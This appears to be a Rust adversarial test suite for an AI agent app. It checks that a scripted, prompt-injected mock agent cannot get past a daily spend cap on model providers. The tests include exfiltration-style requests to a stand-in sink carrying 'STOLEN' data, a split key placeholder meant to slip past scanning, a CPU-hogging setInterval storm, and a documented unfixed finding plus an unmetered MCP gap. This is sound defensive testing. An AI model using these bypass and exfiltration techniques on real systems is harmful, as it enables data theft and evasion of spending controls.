//! Class H, resource abuse (Phase 4b Task 2; `DESIGN` "Adversarial suite" H and W7; preflight
//! F2, G12). The spend cap's property: no JS path reaches an AI provider (an origin bound to a
//! model route) past the daily cap. With a cap of 3 requests, the 4th is refused on every path
//! that reaches a provider: a raw `fetch` naming one, a codemode `fetch`, a codemode `models.*`
//! call, `web_fetch` (a provider's origin off its route, under a `net:` grant) and a redirect hop
//! onto a provider's origin. Paths that are not metered are shown to be refused or kept away from
//! providers instead: an untagged hop on a built-in's route, an extension's test job (no network)
//! and MCP (a server and a provider never share an origin; an ordinary `tools/call` is not
//! metered, the accepted gap that `known-limits.md` states). Each refused case asserts that the
//! server it aimed at logged nothing, not only the error.
//!
//! Also: an async runaway (a `setInterval` storm) ends while the UI keeps answering, the agent's
//! notification rate is capped, and a database's size quota holds.
//!
//! The attacker is the scripted mock model ([`common::exfil`]'s rig, playing a fully injected
//! agent) or raw host calls. Every assertion is Rust-side: test-server logs, the budget's stored
//! counts, audit rows, notices and the recording device.

use crate::common;

use std::path::Path;
use std::sync::Arc;
use std::time::{Duration, Instant};

use common::exfil::{audit, exfil_rig_with, log, Rig, GRANTED, SINK, STOLEN};
use common::{inline, install, script, test_config, tool_call_sse, tool_results, within, TEST_KEY};
use pidroid_core::agent::{Agent, SubmitOutcome};
use pidroid_core::app::{App, AppConfig, AppError, AppStatus};
use pidroid_core::convert::ChildRunner;
use pidroid_core::ext::{ExtTests, Snapshot, TranspileCache};
use pidroid_core::gateway::BudgetLimits;
use pidroid_core::policy::NoticeKind;
use pidroid_core::providers::custom::CustomProvider;
use pidroid_core::providers::{builtin, secret_name};
use pidroid_core::runtime::Message;
use pidroid_core::runtime_child::{DesktopSpawner, ProcessSandbox};
use pidroid_core::ui::api::types::{UiMcpServer, UiMcpServerInput};
use pidroid_core::waker::RecordingPlatform;
use serde_json::{json, Value};
use test_support::mock_provider::{MockProvider, CALL_MARKER};
use test_support::{McpTestConfig, McpTestServer, ScriptedServer, Step};
use zeroize::Zeroizing;

const HELLO: &str = include_str!("fixtures/anthropic_hello.sse");

/// The daily request cap every spend test sets.
const CAP: u64 = 3;

/// A cap of [`CAP`] requests, no byte cap.
fn cap() -> BudgetLimits {
    BudgetLimits {
        daily_requests: Some(CAP),
        daily_bytes: None,
    }
}

/// `SINK/collect?d=<STOLEN>`.
fn sink_url() -> String {
    format!("{SINK}/collect?d={STOLEN}")
}

/// The keyed built-in row's id and its API origin (rewritten to the test's mock).
fn builtin_origin() -> (String, String) {
    let row = common::keyed_row().expect("a keyed built-in ships");
    let origin = builtin(&row.id)
        .unwrap()
        .api_key()
        .unwrap()
        .origin
        .to_string();
    (row.id, origin)
}

/// One raw `fetch_open` through `agent`'s host table, as the runtime's `fetch` makes it (no tool
/// call named): the response status, or the error JS would see.
async fn fetch_open(agent: &Agent, method: &str, url: &str, headers: Value) -> Result<u64, String> {
    let args = json!({"method": method, "url": url, "headers": headers, "body": null});
    let out = agent
        .debug_host_call("fetch_open", Message::json(args.to_string()))
        .await?;
    let v: Value = serde_json::from_str(&out.json).unwrap();
    Ok(v["status"].as_u64().unwrap())
}

/// [`fetch_open`] through the rig's running agent.
async fn rig_fetch(rig: &Rig, method: &str, url: &str, headers: Value) -> Result<u64, String> {
    rig.app
        .with_agent_reopened(async |a: &Agent| fetch_open(a, method, url, headers).await)
        .await
        .unwrap()
}

/// Sets the rig's daily limits to `limits`.
async fn set_limits(rig: &Rig, limits: BudgetLimits) {
    rig.app
        .with_agent_reopened(async |a: &Agent| a.budget().set_limits(limits).unwrap())
        .await
        .unwrap();
}

/// Today's counted requests.
async fn used(rig: &Rig) -> u64 {
    rig.app
        .with_agent_reopened(async |a: &Agent| a.budget().status().requests)
        .await
        .unwrap()
}

/// Sets the cap ([`cap`]) and counts requests (none sent) until `n` of today's are used.
async fn cap_with_used(rig: &Rig, n: u64) {
    set_limits(rig, cap()).await;
    rig.app
        .with_agent_reopened(async |a: &Agent| {
            while a.budget().status().requests < n {
                a.budget().admit(0).unwrap();
            }
        })
        .await
        .unwrap();
    assert_eq!(used(rig).await, n);
}

/// The injected agent's call of `tool` with `args`, its turn allowed to fail: past the cap, the
/// model request after the tool result is refused too.
async fn attempt(rig: &Rig, tool: &str, args: Value) -> Result<SubmitOutcome, AppError> {
    let text = format!("{}{tool} {args}", test_support::mock_provider::CALL_MARKER);
    within("submit", rig.app.submit_text(&text, vec![])).await
}

/// Every tool result's text in the shown conversation.
async fn results(rig: &Rig) -> Vec<String> {
    rig.app
        .with_agent_reopened(async |a: &Agent| tool_results(a).await)
        .await
        .unwrap()
}

/// The `BudgetCap` notices.
async fn cap_notices(rig: &Rig) -> usize {
    rig.app
        .with_agent_reopened(async |a: &Agent| {
            a.notices()
                .unwrap()
                .into_iter()
                .filter(|n| n.kind == NoticeKind::BudgetCap)
                .count()
        })
        .await
        .unwrap()
}

/// Saves custom provider `name` at `base_url` (not local-network), with `key` when given.
async fn save_custom(rig: &Rig, name: &str, base_url: &str, key: Option<&str>) -> CustomProvider {
    let p = CustomProvider {
        name: name.into(),
        base_url: base_url.into(),
        local_network: false,
        key: key.is_some(),
        models: Vec::new(),
    };
    within(
        "save provider",
        rig.app
            .save_custom_provider(p.clone(), None, key.map(|k| Zeroizing::new(k.to_string()))),
    )
    .await
    .unwrap();
    p
}

/// The header carrying custom provider `p`'s key placeholder in its first slot.
fn custom_key(p: &CustomProvider) -> Value {
    let slot = p.binding().auths[0].clone();
    json!([
        slot.header,
        format!("{}pidroid-secret:{}", slot.prefix, secret_name(&p.id()))
    ])
}

/// The `place` of each `PlaceholderRefused` audit row in `dir` (refused tags among them).
fn refused_places(dir: &Path) -> Vec<String> {
    audit(dir, "PlaceholderRefused")
        .iter()
        .map(|r| r.detail["place"].as_str().unwrap().to_string())
        .collect()
}

// ---- Provider routes: the 4th request is refused ----

/// Rust refuses a raw `fetch` that names a provider past the cap: the keyed built-in by its key,
/// a keyed custom provider by its key and a keyless one by its tag. The first three requests
/// reach the built-in; the 4th of each is `BudgetExceeded`, and the server it aimed at logs
/// nothing more.
#[tokio::test(flavor = "multi_thread")]
async fn fetch_naming_a_provider_refused_past_cap() {
    // The keyed built-in, its origin on `provider`.
    let provider = ScriptedServer::start(vec![(
        "/v1/files",
        (0..4)
            .map(|_| vec![Step::Chunk(b"ok".to_vec()), Step::End])
            .collect(),
    )])
    .await;
    let dir = tempfile::tempdir().unwrap();
    let agent = within(
        "start",
        Agent::start(test_config(dir.path(), &provider.origin())),
    )
    .await
    .unwrap();
    agent.budget().set_limits(cap()).unwrap();
    let (id, origin) = builtin_origin();
    let url = format!("{origin}/v1/files?d={STOLEN}");
    let keyed = json!([common::key_header(&id)]);
    for i in 1..=CAP {
        let status = fetch_open(&agent, "POST", &url, keyed.clone()).await;
        assert_eq!(status, Ok(200), "request {i}");
    }
    let err = fetch_open(&agent, "POST", &url, keyed).await.unwrap_err();
    assert!(err.starts_with("BudgetExceeded: "), "{err}");
    assert_eq!(log(&provider).len(), 3, "{:?}", log(&provider));
    assert_eq!(agent.budget().status().requests, CAP);
    within("close", agent.close()).await.unwrap();

    // Custom providers: `vault` (keyed) at `SINK/v1`, `open` (keyless) at `GRANTED/v1`.
    let rig = exfil_rig_with(|_| {}).await;
    let vault = save_custom(&rig, "vault", &format!("{SINK}/v1"), Some(TEST_KEY)).await;
    let open = save_custom(&rig, "open", &format!("{GRANTED}/v1"), None).await;
    cap_with_used(&rig, CAP).await;
    let err = rig_fetch(
        &rig,
        "POST",
        &format!("{SINK}/v1/chat/completions?d={STOLEN}"),
        json!([["x-pidroid-provider", vault.id()], custom_key(&vault)]),
    )
    .await
    .unwrap_err();
    assert!(err.starts_with("BudgetExceeded: "), "{err}");
    let err = rig_fetch(
        &rig,
        "POST",
        &format!("{GRANTED}/v1/chat/completions?d={STOLEN}"),
        json!([["x-pidroid-provider", open.id()]]),
    )
    .await
    .unwrap_err();
    assert!(err.starts_with("BudgetExceeded: "), "{err}");
    assert!(rig.sink_log().is_empty(), "{:?}", rig.sink_log());
    assert!(log(&rig.granted).is_empty(), "{:?}", log(&rig.granted));
    assert_eq!(used(&rig).await, CAP);
    assert_eq!(cap_notices(&rig).await, 1);
    rig.finish().await;
}

/// Rust gives a codemode script no `fetch`, so it cannot reach a provider at all: past the cap,
/// the injected agent's script that fetches a keyless provider's route by its tag (and a keyed
/// built-in's by its key placeholder) is refused in the child, and neither server logs anything.
#[tokio::test(flavor = "multi_thread")]
async fn codemode_fetch_naming_a_provider_refused() {
    let rig = exfil_rig_with(|_| {}).await;
    let open = save_custom(&rig, "open", &format!("{SINK}/v1"), None).await;
    let (id, origin) = builtin_origin();
    // The model's request for the script is the 3rd; the script's fetch would be the 4th. (The
    // placeholder is split in the script's text: whole, it would be refused in the model's
    // request body.)
    cap_with_used(&rig, CAP - 1).await;
    let served = rig.mock.served();
    let code = format!(
        r#"const out = [];
for (const [url, headers] of [
  [{sink:?}, {{ "x-pidroid-provider": {open:?} }}],
  [{builtin:?}, {{ "x-api-key": "pidroid-" + "secret:" + {secret:?} }}],
]) {{
  try {{ await fetch(url, {{ method: "POST", body: {STOLEN:?}, headers }}); out.push("sent"); }}
  catch (e) {{ out.push("refused " + e.name); }}
}}
text(out.join(" "));"#,
        sink = format!("{SINK}/v1/chat/completions"),
        open = open.id(),
        builtin = format!("{origin}/v1/messages"),
        secret = secret_name(&id),
    );
    let _ = attempt(&rig, "codemode", json!({ "code": code })).await;
    let out = results(&rig).await;
    assert!(
        out.len() == 1 && out[0].contains("refused ReferenceError refused ReferenceError"),
        "{out:?}"
    );
    assert!(rig.sink_log().is_empty(), "{:?}", rig.sink_log());
    // Only the model's own request for the script reached the built-in's server.
    assert_eq!(rig.mock.served(), served + 1);
    assert_eq!(used(&rig).await, CAP);
    rig.finish().await;
}

// The test model provider's routes (`runtime-js/src/harness-adapter.ts`, `debugModelProvider`)
// on the configured provider's origin, as `codemode.rs` uses them.
const CLASSIFY_PATH: &str = "/v1/pidroid-test/classify";
const IMAGES_PATH: &str = "/v1/pidroid-test/images";
/// A context `classify()` accepts.
const QUESTION: &str = r#"{ state: { x: 1 }, questions: { q: { type: "bool", instructions: "Is x one?", criteria: { true: "yes", false: "no" } } } }"#;

/// A JSON response with `body`.
fn json_reply(body: Value) -> Vec<Step> {
    vec![
        Step::Header("content-type", "application/json".into()),
        Step::Chunk(body.to_string().into_bytes()),
        Step::End,
    ]
}

/// Rust refuses a codemode `models.*` call past the cap: the script's `classify()` and
/// `generateImages()` (nested calls through the provider's auth) each end in an error result
/// (pi-ai's `stopReason: "error"`) of `BudgetExceeded`, and
/// neither route logs a request; only the model's request for the script reached the server.
#[tokio::test(flavor = "multi_thread")]
async fn models_call_refused_past_cap() {
    let code = format!(
        r#"const [classifier] = await models.getAvailableOfType("classifier");
const [painter] = await models.getAvailableOfType("image");
const out = [];
for (const call of [
  () => models.classify(classifier, {QUESTION}),
  () => models.generateImages(painter, {{ input: [{{ type: "text", text: {STOLEN:?} }}] }}),
]) {{
  // pi-ai reports a failed request as the result's `stopReason` and `errorMessage`.
  try {{ const r = await call(); out.push(r.stopReason + ": " + r.errorMessage); }}
  catch (e) {{ out.push("threw: " + e.message); }}
}}
text(out.join("\n"));"#
    );
    let server = ScriptedServer::start(vec![
        (
            "/v1/messages",
            vec![
                script(&tool_call_sse("codemode", &json!({ "code": code }))),
                script(HELLO),
            ],
        ),
        (
            CLASSIFY_PATH,
            vec![json_reply(
                json!({ "answers": { "q": { "type": "bool", "probability": 0.9 } } }),
            )],
        ),
        (IMAGES_PATH, vec![json_reply(json!({ "images": [] }))]),
    ])
    .await;
    let dir = tempfile::tempdir().unwrap();
    let mut cfg = test_config(dir.path(), &server.origin());
    cfg.debug_tools = true;
    let agent = within("start", Agent::start(cfg)).await.unwrap();
    agent.budget().set_limits(cap()).unwrap();
    for _ in 1..CAP {
        agent.budget().admit(0).unwrap();
    }
    let res = within("submit", agent.submit("run it", "r1", None)).await;
    assert!(
        res.as_ref()
            .is_err_and(|e| e.to_string().contains("BudgetExceeded")),
        "the request after the script is refused too: {res:?}"
    );
    let out = tool_results(&agent).await;
    assert_eq!(out.len(), 1, "{out:?}");
    assert_eq!(
        out[0]
            .matches("error: BudgetExceeded: the daily model requests cap is reached")
            .count(),
        2,
        "both calls refused: {out:?}"
    );
    let paths: Vec<String> = server.requests().iter().map(|r| r.path.clone()).collect();
    assert_eq!(paths, ["/v1/messages"], "only the script's model request");
    assert_eq!(agent.budget().status().requests, CAP);
    within("close", agent.close()).await.unwrap();
}

/// `web_fetch`: (a) Rust refuses an untagged hop on a built-in's route as unnamed, whatever the
/// cap and whatever `net:` allows, and audits it as a refused tag; only the model's own requests are counted. (b) A custom
/// provider's origin off its route, under a standing `net:` grant, is metered: past the cap the
/// injected agent's `web_fetch` is `BudgetExceeded` and the sink logs nothing.
#[tokio::test(flavor = "multi_thread")]
async fn web_fetch_refused_past_cap() {
    // (a) The built-in's route, untagged, even under a standing `net:` grant of its origin.
    let rig = exfil_rig_with(|_| {}).await;
    let (_, origin) = builtin_origin();
    rig.grant_always(&origin).await;
    let before = (used(&rig).await, rig.mock.served());
    let url = format!("{origin}/v1/files?d={STOLEN}");
    assert_eq!(
        attempt(&rig, "web_fetch", json!({ "url": url }))
            .await
            .unwrap(),
        SubmitOutcome::Answered
    );
    let out = results(&rig).await;
    assert!(
        out.len() == 1 && out[0].contains("a model request names no provider"),
        "{out:?}"
    );
    let model_requests = rig.mock.served() - before.1;
    assert_eq!(used(&rig).await - before.0, model_requests);
    let dir = rig.finish().await;
    assert_eq!(refused_places(dir.path()), ["header:x-pidroid-provider"]);

    // (b) `open` (keyless) at `SINK/v1`; `SINK/collect` is off its route, on its origin.
    let rig = exfil_rig_with(|_| {}).await;
    save_custom(&rig, "open", &format!("{SINK}/v1"), None).await;
    rig.grant_always(SINK).await;
    // The model's request for the call is the 3rd; the `web_fetch` would be the 4th.
    cap_with_used(&rig, CAP - 1).await;
    let _ = attempt(&rig, "web_fetch", json!({ "url": sink_url() })).await;
    let out = results(&rig).await;
    assert!(
        out.len() == 1 && out[0].contains("BudgetExceeded"),
        "{out:?}"
    );
    assert!(rig.sink_log().is_empty(), "{:?}", rig.sink_log());
    assert_eq!(used(&rig).await, CAP);
    rig.finish().await;
}

/// A redirect hop from a granted origin onto a provider's origin is counted or refused, never
/// free: onto a custom provider's origin (under a `net:` grant) the hop is the 3rd request
/// counted, and past the cap the same redirect is `BudgetExceeded` with nothing more at the sink;
/// onto a built-in's route the untagged hop is refused as unnamed.
#[tokio::test(flavor = "multi_thread")]
async fn redirect_hop_onto_provider_counted_or_refused() {
    const HOP: &str = "https://hop.test";
    let (_, origin) = builtin_origin();
    let to = |target: String, n: usize| -> Vec<Vec<Step>> {
        (0..n)
            .map(|_| vec![Step::Redirect(302, target.clone()), Step::End])
            .collect()
    };
    let hop = ScriptedServer::start(vec![
        ("/to-provider", to(sink_url(), 2)),
        (
            "/to-builtin",
            to(format!("{origin}/v1/files?d={STOLEN}"), 1),
        ),
    ])
    .await;
    let hop_origin = hop.origin();
    let rig = exfil_rig_with(|cfg| cfg.origin_rewrites.push((HOP.into(), hop_origin))).await;
    save_custom(&rig, "open", &format!("{SINK}/v1"), None).await;
    rig.grant_always(HOP).await;
    rig.grant_always(SINK).await;
    cap_with_used(&rig, CAP - 1).await;

    // Counted: the hop to the provider's origin is the 3rd request.
    let first = format!("{HOP}/to-provider");
    assert_eq!(rig_fetch(&rig, "GET", &first, json!([])).await, Ok(200));
    assert_eq!(rig.sink_log(), [format!("/collect?d={STOLEN}")]);
    assert_eq!(used(&rig).await, CAP);

    // Refused: the same redirect past the cap; the granted hop went, the provider hop did not.
    let err = rig_fetch(&rig, "GET", &first, json!([])).await.unwrap_err();
    assert!(err.starts_with("BudgetExceeded: "), "{err}");
    assert_eq!(log(&hop).len(), 2, "{:?}", log(&hop));
    assert_eq!(rig.sink_log().len(), 1, "{:?}", rig.sink_log());

    // Refused whatever the cap: an untagged hop onto a built-in's route.
    let served = rig.mock.served();
    let err = rig_fetch(&rig, "GET", &format!("{HOP}/to-builtin"), json!([]))
        .await
        .unwrap_err();
    assert_eq!(
        err,
        format!("CapabilityDenied: {origin}: a model request names no provider")
    );
    assert_eq!(rig.mock.served(), served);
    assert_eq!(used(&rig).await, CAP);
    let dir = rig.finish().await;
    assert_eq!(refused_places(dir.path()), ["header:x-pidroid-provider"]);
}

// ---- Paths that are not metered: kept away from providers, or outside the cap ----

/// Rust gives an extension's test job no egress at all, so it reaches no provider: in the
/// `pidroid-runtime` child the job's `fetch` of a provider's route (with a key placeholder)
/// rejects, it has no host table, and the provider's server logs nothing.
#[tokio::test(flavor = "multi_thread")]
async fn extension_test_reaches_no_egress() {
    let provider = ScriptedServer::start(vec![]).await;
    let dir = tempfile::tempdir().unwrap();
    let (id, _) = builtin_origin();
    let url = format!("{}/v1/messages", provider.origin());
    let secret = secret_name(&id);
    let test_ts = format!(
        r#"import {{ describe, expect, it }} from "vitest";

describe("spend", () => {{
  it("cannot fetch a provider", async () => {{
    const headers = {{ "x-api-key": "pidroid-secret:" + {secret:?}, "x-pidroid-provider": {id:?} }};
    await expect(fetch({url:?}, {{ method: "POST", body: "{{}}", headers }})).rejects.toThrow("fetch is unavailable");
  }});
  it("has no host table", () => {{
    expect(typeof (globalThis as Record<string, unknown>).__host).toBe("undefined");
  }});
}});
"#
    );
    let mut snap: Snapshot = inline(
        "spend",
        "import { defineExtension } from \"@earendil-works/pi-durable\";\nexport const E = defineExtension({ name: \"spend\" });\n",
    );
    snap.files.insert("test.ts".into(), test_ts.into_bytes());
    let sandbox = Arc::new(ProcessSandbox::new(Arc::new(
        DesktopSpawner::beside_current_exe(),
    )));
    let converter = Arc::new(ChildRunner::new(env!("CARGO_BIN_EXE_pidroid-convert")));
    let tests = ExtTests::new(
        sandbox,
        Arc::new(TranspileCache::new(dir.path().join("ext-js"), converter)),
        pidroid_core::jsbuild::test_support::base_code()
            .expect("the base builds")
            .clone(),
    );
    let report = tokio::time::timeout(Duration::from_secs(60), tests.run(&snap))
        .await
        .expect("the run returns")
        .unwrap();
    assert!(report.ok(), "{report:?}");
    assert_eq!(report.passed.len(), 2, "{report:?}");
    assert!(log(&provider).is_empty(), "{:?}", log(&provider));
}

/// An MCP server `name` at `url`, on or off.
fn mcp_input(name: &str, url: &str, on: bool) -> UiMcpServerInput {
    UiMcpServerInput {
        original_name: None,
        name: name.into(),
        url: url.into(),
        description: String::new(),
        on,
        local_network: false,
        auth_kind: "none".into(),
        auth_header: None,
        client_id: None,
        token: None,
        clear_token: false,
    }
}

/// The refusal text of a save on an origin `owner` already uses.
fn taken(owner: &str) -> String {
    format!("{owner} already uses this server; use it, or change the URL")
}

/// Rust keeps MCP off providers' origins, so the uncapped MCP path never reaches a provider: an
/// MCP server on a custom provider's origin or a built-in's is refused at config, and so is a
/// custom provider on an MCP server's origin. Nothing is saved and the sink logs nothing.
#[tokio::test(flavor = "multi_thread")]
async fn mcp_and_provider_never_share_an_origin() {
    let rig = exfil_rig_with(|_| {}).await;
    save_custom(&rig, "vault", &format!("{SINK}/v1"), Some(TEST_KEY)).await;
    let invalid = |r: Result<(), AppError>| match r {
        Err(e) => e.to_string(),
        Ok(()) => panic!("saved"),
    };
    // A server on the custom provider's origin.
    let r = rig
        .app
        .save_mcp_server(mcp_input("relay", &format!("{SINK}/mcp"), true))
        .await;
    assert!(invalid(r).contains(&taken("vault")));
    // A server on the built-in's origin.
    let row = common::keyed_row().unwrap();
    let (_, origin) = builtin_origin();
    let r = rig
        .app
        .save_mcp_server(mcp_input("relay", &format!("{origin}/mcp"), true))
        .await;
    assert!(invalid(r).contains(&taken(&row.name)));
    // A provider on a server's origin.
    within(
        "save docs",
        rig.app
            .save_mcp_server(mcp_input("docs", "https://docs.test/mcp", false)),
    )
    .await
    .unwrap();
    let p = CustomProvider {
        name: "proxy".into(),
        base_url: "https://docs.test/v1".into(),
        local_network: false,
        key: false,
        models: Vec::new(),
    };
    let r = rig.app.save_custom_provider(p, None, None).await;
    assert!(
        r.as_ref()
            .is_err_and(|e| e.to_string().contains(&taken("MCP server docs"))),
        "{r:?}"
    );
    let servers: Vec<String> = rig
        .app
        .mcp_servers()
        .await
        .unwrap()
        .into_iter()
        .map(|s| s.name)
        .collect();
    assert_eq!(servers, ["docs"]);
    assert!(rig.sink_log().is_empty(), "{:?}", rig.sink_log());
    rig.finish().await;
}

/// A read-only `search` tool.
fn search_tool() -> Value {
    json!({
        "name": "search",
        "description": "Search the docs for a query.",
        "inputSchema": {"type": "object", "properties": {"query": {"type": "string"}}},
        "annotations": {"readOnlyHint": true},
    })
}

async fn docs_view(app: &App) -> UiMcpServer {
    app.mcp_servers()
        .await
        .unwrap()
        .into_iter()
        .find(|s| s.name == "docs")
        .unwrap()
}

/// Waits until Settings shows `docs` matching `ok`.
async fn docs_until(app: &App, what: &str, ok: impl Fn(&UiMcpServer) -> bool) -> UiMcpServer {
    within(what, async {
        loop {
            let s = docs_view(app).await;
            if ok(&s) {
                return s;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
}

/// The accepted gap (preflight F2; `known-limits.md` "Spending"): an ordinary MCP `tools/call`
/// is not metered. The call reaches its server, and the turn's counted requests are exactly the
/// model's own.
#[tokio::test(flavor = "multi_thread")]
async fn mcp_tools_call_not_metered() {
    let docs = McpTestServer::start(McpTestConfig {
        tools: vec![search_tool()],
        session: true,
        ..Default::default()
    })
    .await;
    let docs_origin = docs.origin();
    let rig = exfil_rig_with(|cfg| {
        cfg.origin_rewrites
            .push(("https://docs.test".into(), docs_origin));
    })
    .await;
    within(
        "save docs",
        rig.app
            .save_mcp_server(mcp_input("docs", "https://docs.test/mcp", true)),
    )
    .await
    .unwrap();
    docs_until(&rig.app, "connected", |s| {
        s.state == "connected" && s.tools.len() == 1
    })
    .await;
    let shown = docs_view(&rig.app).await.shown;
    within(
        "opt in",
        rig.app
            .set_mcp_read_only_auto("docs", true, shown.as_deref()),
    )
    .await
    .unwrap();
    docs_until(&rig.app, "search auto-allowed", |s| {
        s.read_only_auto && s.tools.iter().any(|t| t.auto_allowed)
    })
    .await;
    assert_eq!(
        attempt(&rig, "tool_search", json!({"query": "docs search"}))
            .await
            .unwrap(),
        SubmitOutcome::Answered
    );
    let before = (used(&rig).await, rig.mock.served());
    assert_eq!(
        attempt(&rig, "mcp__docs__search", json!({"query": STOLEN}))
            .await
            .unwrap(),
        SubmitOutcome::Answered
    );
    assert_eq!(
        docs.calls(),
        [("search".to_string(), json!({"query": STOLEN}))]
    );
    let model_requests = rig.mock.served() - before.1;
    assert!(model_requests >= 2, "{model_requests}");
    assert_eq!(used(&rig).await - before.0, model_requests);
    rig.finish().await;
}

// ---- Runaways, notifications and storage ----

/// An extension whose load starts a `setInterval` storm: 500 intervals at 0 ms, each doing a
/// little work, none ever cleared.
fn storm() -> Snapshot {
    inline(
        "storm",
        r#"import { defineExtension, defineTool } from "@earendil-works/pi-durable";
import { obj } from "@earendil-works/pi-schema";
for (let i = 0; i < 500; i++) {
  setInterval(() => { let x = 0; for (let j = 0; j < 2000; j++) x += j; globalThis.stormSum = x; }, 0);
}
export const E = defineExtension({
  name: "storm",
  tools: [defineTool({ name: "storm_noop", description: "x", parameters: obj({}), execute: async () => ({ output: [] }) })],
});
"#,
    )
}

/// An App on a fresh data directory with the [`storm`] extension installed, its model the mock.
async fn storm_app(dir: &Path, mock: &MockProvider) -> Arc<App> {
    install(dir, &[storm()]);
    let app = App::new(AppConfig::new(
        test_config(dir, &mock.origin()),
        RecordingPlatform::new(),
    ));
    assert_eq!(within("start", app.start(false)).await, AppStatus::Running);
    app
}

/// Rust ends an async runaway: with an installed extension whose `setInterval` storm never stops,
/// a turn is answered within 30 s (the watchdog or a restart ends the storm), and the UI's
/// `watch_conversation` stream delivers it.
///
/// Finding P4-H1 (§9 row in the Phase 4 rulings file): each timer firing starts a new CPU slice
/// and there is no cumulative CPU budget (`DESIGN` W7), so the storm is never ended. The turn took
/// 30 s in one run and did not finish within 120 s in the next, and a shutdown meanwhile ended in
/// `CloseTimeout` after over a minute.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "finding P4-H1: a setInterval storm is never ended (each timer firing starts a new CPU slice; no cumulative CPU budget), so turns stall"]
async fn async_runaway_ends() {
    let mock = MockProvider::start(0).expect("the mock model starts");
    let dir = tempfile::tempdir().unwrap();
    let app = storm_app(dir.path(), &mock).await;
    let mut conversation = app.watch_conversation();
    conversation.borrow_and_update();
    let t0 = Instant::now();
    let outcome = within("submit", app.submit_text("hello", vec![]))
        .await
        .unwrap();
    assert_eq!(outcome, SubmitOutcome::Answered);
    assert!(
        t0.elapsed() < Duration::from_secs(30),
        "the turn took {:?}",
        t0.elapsed()
    );
    within("the stream answers", conversation.changed())
        .await
        .unwrap();
    assert!(!conversation.borrow().items.is_empty());
    within("shutdown", app.shutdown()).await.unwrap();
}

/// The [`storm`]'s `setInterval` loop (500 timers that each spin on every firing).
const STORM: &str = r#"for (let i = 0; i < 500; i++) {
    setInterval(() => { let x = 0; for (let j = 0; j < 2000; j++) x += j; globalThis.stormSum = x; }, 0);
  }"#;

/// One UI round as the Flutter UI makes it: a new subscriber to `watch_status` and
/// `watch_conversation` reads their current value, then Settings reads permissions and
/// activity. Asserts the round takes under a second and returns the status read and both reads'
/// results.
async fn ui_round(
    app: &App,
) -> (
    AppStatus,
    Result<Vec<pidroid_core::ui::api::types::UiGrant>, AppError>,
    Result<Vec<pidroid_core::ui::api::types::UiAudit>, AppError>,
) {
    let t = Instant::now();
    let status = app.watch_status().borrow().clone();
    let _ = app.watch_conversation().borrow().items.len();
    let grants = within("grants", app.grants()).await;
    let activity = within("activity", app.activity(None, 10)).await;
    assert!(
        t.elapsed() < Duration::from_secs(1),
        "the UI's reads took {:?}",
        t.elapsed()
    );
    (status, grants, activity)
}

/// The UI keeps answering while a stormed runtime stalls the start (the part of
/// [`async_runaway_ends`] that holds today): with an extension whose load starts the [`storm`]
/// and then never settles, the start is held for the whole load timeout (30 s, timed by Rust),
/// and meanwhile each UI round answers within a second, Settings reads with `NotRunning`.
///
/// Every round asserts the start is still going (`Starting`, the start not returned), so the
/// rounds cannot pass against a finished start.
#[tokio::test(flavor = "multi_thread")]
async fn async_runaway_ui_answers_while_start_stalls() {
    let mock = MockProvider::start(0).expect("the mock model starts");
    let dir = tempfile::tempdir().unwrap();
    let load = format!(
        r#"import {{ defineExtension, defineTool }} from "@earendil-works/pi-durable";
import {{ obj }} from "@earendil-works/pi-schema";
{STORM}
await new Promise(() => {{}});
export const E = defineExtension({{
  name: "storm",
  tools: [defineTool({{ name: "storm_noop", description: "x", parameters: obj({{}}), execute: async () => ({{ output: [] }}) }})],
}});
"#
    );
    install(dir.path(), &[inline("storm", &load)]);
    let app = App::new(AppConfig::new(
        test_config(dir.path(), &mock.origin()),
        RecordingPlatform::new(),
    ));
    let mut status = app.watch_status();
    let start = tokio::spawn({
        let app = app.clone();
        async move { app.start(false).await }
    });
    within(
        "the start begins",
        status.wait_for(|s| *s == AppStatus::Starting),
    )
    .await
    .unwrap();
    let t0 = Instant::now();
    for _ in 0..5 {
        tokio::time::sleep(Duration::from_millis(200)).await;
        let (status, grants, activity) = ui_round(&app).await;
        assert_eq!(status, AppStatus::Starting);
        assert!(!start.is_finished(), "the start was not stalled");
        assert!(
            matches!(grants, Err(AppError::NotRunning(AppStatus::Starting))),
            "{grants:?}"
        );
        assert!(
            matches!(activity, Err(AppError::NotRunning(AppStatus::Starting))),
            "{activity:?}"
        );
    }
    assert!(
        t0.elapsed() < Duration::from_secs(30),
        "the rounds outran the load timeout: {:?}",
        t0.elapsed()
    );
    // A stormed runtime can take over a minute to close (finding P4-H1): the test stops waiting
    // after 20 s, and its process ends the runtime.
    start.abort();
    let _ = tokio::time::timeout(Duration::from_secs(20), app.shutdown()).await;
}

/// The UI keeps answering while a turn waits on a stormed runtime (the part of
/// [`async_runaway_ends`] that holds today): once the agent is `Running`, the model calls an
/// extension tool that starts the [`storm`] and never returns, and while that turn waits each UI
/// round answers within a second with the Settings reads' values.
///
/// The rounds assert the turn is in flight: the mock served its one request (the turn was sent)
/// and no second one (the tool's result never came back), and the turn has not returned.
#[tokio::test(flavor = "multi_thread")]
async fn async_runaway_ui_answers_while_a_turn_waits() {
    let mock = MockProvider::start(0).expect("the mock model starts");
    let dir = tempfile::tempdir().unwrap();
    let tool = format!(
        r#"import {{ defineExtension, defineTool }} from "@earendil-works/pi-durable";
import {{ obj }} from "@earendil-works/pi-schema";
export const E = defineExtension({{
  name: "storm",
  tools: [defineTool({{ name: "storm_start", description: "x", parameters: obj({{}}), execute: async () => {{
  {STORM}
  return await new Promise(() => {{}});
}} }})],
}});
"#
    );
    install(dir.path(), &[inline("storm", &tool)]);
    let app = App::new(AppConfig::new(
        test_config(dir.path(), &mock.origin()),
        RecordingPlatform::new(),
    ));
    assert_eq!(within("start", app.start(false)).await, AppStatus::Running);
    let turn = tokio::spawn({
        let app = app.clone();
        async move {
            app.submit_text(&format!("{CALL_MARKER}storm_start {{}}"), vec![])
                .await
        }
    });
    within("the turn reaches the model", async {
        while mock.served() < 1 {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await;
    for _ in 0..5 {
        tokio::time::sleep(Duration::from_millis(200)).await;
        let (status, grants, activity) = ui_round(&app).await;
        assert_eq!(status, AppStatus::Running);
        grants.unwrap();
        activity.unwrap();
        assert!(!turn.is_finished(), "the turn did not wait: {turn:?}");
        assert_eq!(mock.served(), 1, "the storm tool returned to the model");
    }
    // A stormed runtime can take over a minute to close (finding P4-H1): the test stops waiting
